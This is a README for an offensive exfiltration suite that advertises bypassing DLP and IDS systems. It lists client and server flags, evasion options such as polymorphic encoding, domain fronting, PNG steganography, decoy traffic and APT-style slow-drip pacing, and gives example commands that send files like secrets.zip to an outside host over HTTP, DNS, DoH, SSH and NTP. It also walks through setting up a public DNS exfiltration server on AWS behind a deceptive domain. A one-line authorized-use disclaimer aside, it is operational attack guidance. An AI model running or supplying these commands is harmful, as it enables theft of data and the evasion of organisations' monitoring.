# 🚀 God-Level Exfiltration Suite (DLP-Bypass-Pro)

A highly advanced, multi-protocol data exfiltration suite designed to bypass modern DLP (Data Loss Prevention) and IDS/IPS systems. 

> [!WARNING]
> This tool is for authorized security testing and research purposes only.

---

## 🔥 Key Features

- **11+ Protocols**: HTTP (POST/GET/Header), DNS, DoH (DNS-over-HTTPS), FTP, SSH, MySQL, MongoDB, PostgreSQL, NTP, SMTP, and WebSockets.
- **Stealth Gaps**:
  - **Polymorphic Encoding**: Rotates Base64, Hex, Zlib, and Gzip compression per packet to defeat signature-based detection.
  - **Domain Fronting**: Mask traffic behind legitimate domains (e.g., Cloudflare, Google).
  - **Steganography**: Embeds payloads inside valid PNG images (HTTP sub-protocols).
  - **Decoy Traffic**: Injects random noise packets to blend with regular network activity.
- **Reliability**:
  - **SHA-256 Integrity**: Automatic file hashing and server-side verification.
  - **Retry & Resume**: State-aware exfiltration that can survive connection drops and resume from the last successful chunk.
  - **Packet Buffering**: Advanced TCP/UDP stream reassembly for fragmented protocol payloads.

---

## 🛠️ Setup & Installation

1. **Python 3.12+** is recommended.
2. **Install Dependencies**:
   ```bash
   pip install cryptography requests paramiko pillow websockets
   ```
3. **Setup Virtual Environment (Optional)**:
   ```bash
   python3 -m venv venv
   source venv/bin/activate
   pip install -r requirements.txt
   ```

---

## �️ Server CLI Reference

The server listens for incoming exfiltration attempts and reassembles the data.

### Standard Flags
- `-b, --bind ADDR`: Interface to bind to (Default: `0.0.0.0`).
- `-k, --key KEY`: Symmetric key for decryption. Must match client.
- `-o, --out DIR`: Directory where recovered files will be stored (Default: `loot`).
- `--protocol PROTO`: Mode to run in. Use `all` to start all listeners simultaneously.
- `--report PATH`: Path to generate the Markdown success report.
- `--domain DOMAIN`: Base domain for DNS exfiltration (e.g., `exfil.test`).
- `-v, --verbose`: Enable debug logging.

### Port Overrides
- `--http-port PORT`: Default `8080`
- `--ftp-port PORT`: Default `2121`
- `--ssh-port PORT`: Default `2222`
- `--mysql-port PORT`: Default `13306`
- `--mongo-port PORT`: Default `27017`
- `--postgres-port PORT`: Default `15432`
- `--dns-port PORT`: Default `5454`
- `--ntp-port PORT`: Default `12345`
- `--smtp-port PORT`: Default `2525`
- `--ws-port PORT`: Default `8765`

---

## 📦 Client CLI Reference

The client chunks, encodes, and transmits the data via the chosen protocol.

### Core Arguments
- `-u, --url ADDR`: Target server IP or Hostname.
- `-f, --file PATH`: File to exfiltrate.
- `-k, --key KEY`: Symmetric key for encryption.
- `-p, --protocol PROTO`: Protocol to use (e.g., `http-post`, `dns`, `doh`).
- `-m, --max-size BYTES`: Maximum size of raw data per chunk.

### Stealth & Pacing
- `--profile NAME`: Presets for timing.
  - `bulk`: No delay (fastest).
  - `normal`: Small random delays.
  - `human`: Large delays (2-15s) to mimic user behavior.
  - `slow-drip`: Tiny chunks with very long delays (APT style).
- `--delay SEC`: Explicit delay between packets.
- `--jitter %`: Random jitter percentage to apply to delay.
- `--decoy`: Send independent noise traffic alongside the exfiltration.
- `--polymorphic`: Rotate encoding/compression algorithms per packet.
- `--stego`: For HTTP protocols, embed payloads inside PNG images.
- `--front-domain DOMAIN`: Set the `Host` header for CDN domain fronting.

### Protocol Specific
- `--domain DOMAIN`: The target domain for DNS/DoH queries.
- `--dns-type TYPE`: DNS record types to use (A, TXT, MX, CNAME).
- `--encoding NAME`: Manually force an encoding (`base64`, `hex`).
- `--compression NAME`: Manually force compression (`zlib`, `gzip`, `none`).

### Reliability
- `--retry N`: Number of times to retry a failed packet.
- `--resume PATH`: Path to a state file. Allows resuming an interrupted transfer.

---

## 📡 Protocol Guide & Examples

### 1. HTTP Sub-Protocols
- **`http-post`**: Conventional POST body exfiltration.
  ```bash
  python3 dlp_client.py -u 1.2.3.4 -f secrets.zip --protocol http-post
  ```
- **`http-get`**: Encodes data into URL query parameters.
  ```bash
  python3 dlp_client.py -u 1.2.3.4 -f secrets.zip --protocol http-get
  ```
- **`http-header`**: Hides data in Cookie and custom X-Headers.
  ```bash
  python3 dlp_client.py -u 1.2.3.4 -f secrets.zip --protocol http-header
  ```

### 2. DNS & Stealth DNS
- **Traditional DNS**: MTU-aware labels avoid common label-length detection.
  ```bash
  python3 dlp_client.py -u ns1.target.com -f data.db --protocol dns --domain target.com
  ```
- **DNS-over-HTTPS (DoH)**: Bypasses local DNS filtering and looks like normal web traffic.
  ```bash
  python3 dlp_client.py -f data.db --protocol doh --domain target.com
  ```

### 3. Database & App Protocols
- **FTP/SSH/SQL**: Embeds data in authentication fields.
  ```bash
  python3 dlp_client.py -u 1.2.3.4 -f doc.pdf --protocol ssh --retry 10
  ```
- **NTP**: Data hidden in extension fields. High success rate in locked-down environments.
  ```bash
  python3 dlp_client.py -u 1.2.3.4 -f patch.diff --protocol ntp
  ```

---

## ☁️ AWS DNS Setup (Production Grade)

To use DNS exfiltration over the public internet:

1. **Domain**: Register a domain (e.g., `safe-updates.com`).
2. **Glue Records**: In your registrar, point the NS record for `ns1.safe-updates.com` to your EC2 instance's Elastic IP.
3. **AWS Security**: Open **UDP 53** in your Security Group.
4. **Server**:
   ```bash
   sudo python3 dlp_server.py --protocol dns --domain safe-updates.com --bind 0.0.0.0
   ```
5. **Client**:
   ```bash
   python3 dlp_client.py -u ns1.safe-updates.com -f loot.txt --protocol dns --domain safe-updates.com
   ```

---

## � Troubleshooting

- **Root Privileges**: Protocols like `ICMP` or listening on Port `53` require `sudo`.
- **Port Conflicts**: Ensure regular services (MySQL/Postgres) aren't running on the server machine, or use port overrides.
- **Dependencies**: Ensure `websockets` and `paramiko` are installed for those specific protocols.
- **Keys**: Transmission will fail to decode if the `-k` key does not match exactly on both sides.
